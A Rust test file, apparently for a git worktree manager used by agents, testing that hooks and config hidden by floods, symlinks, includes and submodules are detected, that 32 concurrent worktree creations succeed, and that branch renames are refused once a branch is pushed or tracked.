/// The ways around a plain listing of `.git/hooks`: a flood of files, a
/// link to a script elsewhere, config included from another file or kept
/// per worktree, a submodule's hooks, and a project below the top.
#[tokio::test]
async fn git_files_see_through_floods_links_includes_and_submodules() {
    let repo = Repo::new(&[("sub/a.txt", "a\n")]);
    let root = &repo.root;
    git(root, &["config", "--unset", "core.hooksPath"]);
    let w = GitWorktrees::new();
    let files = |dir: PathBuf| {
        let w = &w;
        async move { w.git_files(dir).await.unwrap_or_else(|e| panic!("{e:?}")) }
    };
    let git_dir = root.join(".git");
    put(&git_dir, "hooks/pre-commit", "ok\n");
    for n in 0..201 {
        put(&git_dir, &format!("hooks/a{n:03}"), "junk\n");
    }
    put(&git_dir, "extra.cfg", "[alias]\n\tx = !ls\n");
    git(root, &["config", "include.path", "extra.cfg"]);
    put(&git_dir, "config.worktree", "[core]\n\tfsmonitor = ./x\n");
    put(&git_dir, "modules/m/config", "[core]\n");
    put(&git_dir, "modules/m/hooks/pre-commit", "sh\n");
    put(root, "scripts/hook", "one\n");
    #[cfg(unix)]
    std::os::unix::fs::symlink("../../scripts/hook", git_dir.join("hooks/pre-push"))
        .unwrap_or_else(|e| panic!("{e}"));
    let seen = files(root.clone()).await;
    for name in [
        ".git/hooks/pre-commit",
        ".git/extra.cfg",
        ".git/config.worktree",
        ".git/modules/m/config",
        ".git/modules/m/hooks/pre-commit",
        ".git/hooks (more files)",
    ] {
        assert!(
            seen.files.contains_key(name),
            "{name}: {:?}",
            seen.files.keys()
        );
    }
    assert_eq!(
        seen.files
            .get(".git/hooks (more files)")
            .map(String::as_str),
        Some("1")
    );

    // Edited through the link: the link is the same, what it runs is not.
    #[cfg(unix)]
    {
        put(root, "scripts/hook", "two\n");
        let after = files(root.clone()).await;
        assert_ne!(
            after.files.get(".git/hooks/pre-push"),
            seen.files.get(".git/hooks/pre-push")
        );
    }

    // A project below the top names the hooks folder as its paths do.
    git(root, &["config", "core.hooksPath", "sub/hooks"]);
    let below = files(root.join("sub")).await;
    assert_eq!(below.hooks_in_tree.as_deref(), Some("hooks"));
}

/// git writes a new worktree's entry under `.git/worktrees` file by file,
/// and every `git worktree` command reads all entries: two at once in one
/// repository failed with "failed to read .git/worktrees/<name>/commondir"
/// (eight tasks started together, the soak, 2026-12-11).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn copies_made_at_once_in_one_repository_all_succeed() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = std::sync::Arc::new(GitWorktrees::new());
    let dirs: Vec<PathBuf> = (0..32)
        .map(|n| repo.tmp.path().join("copies").join(format!("agent{n}")))
        .collect();
    let mut made = tokio::task::JoinSet::new();
    for (n, dir) in dirs.iter().enumerate() {
        let (w, root, dir) = (w.clone(), repo.root.clone(), dir.clone());
        made.spawn(async move {
            w.create(root, dir, format!("ovra/agent{n}"), "HEAD".into())
                .await
                .err()
                .map(|e| e.message)
        });
    }
    let mut failed = Vec::new();
    while let Some(done) = made.join_next().await {
        failed.extend(done.unwrap_or_else(|e| panic!("{e}")));
    }
    assert_eq!(failed, Vec::<String>::new());
    assert!(dirs.iter().all(|d| d.join("a.txt").is_file()));
}

#[tokio::test]
async fn a_copys_branch_is_renamed_only_while_it_was_never_pushed() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let root = &repo.root;
    let (_, wt) = repo.worker(&w).await;
    let rename =
        |from: &str, to: &str| w.rename_branch(root.clone(), wt.clone(), from.into(), to.into());
    // Only the branch the copy has checked out.
    assert_eq!(
        rename("main", "ovra/t1/x").await.err().map(|e| e.code),
        Some(ErrorCode::Conflict)
    );
    assert!(rename(BRANCH, "ovra/t1/fix-export").await.is_ok());
    assert_eq!(
        git(&wt, &["symbolic-ref", "--short", "HEAD"]),
        "ovra/t1/fix-export"
    );
    assert!(git_fails(root, &["rev-parse", "--verify", BRANCH]));

    // A remote-tracking branch of its name: it was pushed, so it stays.
    let head = git(&wt, &["rev-parse", "HEAD"]);
    git(
        root,
        &[
            "update-ref",
            "refs/remotes/origin/ovra/t1/fix-export",
            &head,
        ],
    );
    let pushed = rename("ovra/t1/fix-export", "ovra/t1/other").await;
    assert_eq!(pushed.err().map(|e| e.code), Some(ErrorCode::Conflict));
    git(
        root,
        &["update-ref", "-d", "refs/remotes/origin/ovra/t1/fix-export"],
    );
    // So does one with an upstream.
    git(
        root,
        &["config", "branch.ovra/t1/fix-export.remote", "origin"],
    );
    let tracked = rename("ovra/t1/fix-export", "ovra/t1/other").await;
    assert_eq!(tracked.err().map(|e| e.code), Some(ErrorCode::Conflict));
    assert_eq!(
        git(&wt, &["symbolic-ref", "--short", "HEAD"]),
        "ovra/t1/fix-export"
    );
}
